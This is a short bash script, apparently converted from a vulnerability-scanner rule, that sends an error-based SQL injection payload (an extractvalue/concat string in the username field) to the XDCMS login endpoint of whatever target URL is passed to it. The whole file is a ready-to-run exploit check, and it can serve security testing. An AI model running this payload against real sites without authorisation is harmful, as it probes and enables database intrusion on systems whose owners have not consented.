#!/bin/bash
# Converted from pocs\xdcms-sql.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r2=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/index.php?m=member&f=login_save" "username=dd' or extractvalue(0x0a,concat(0x0a,$r1*$r2))#&password=dd&submit=+%B5%C7+%C2%BC+
"
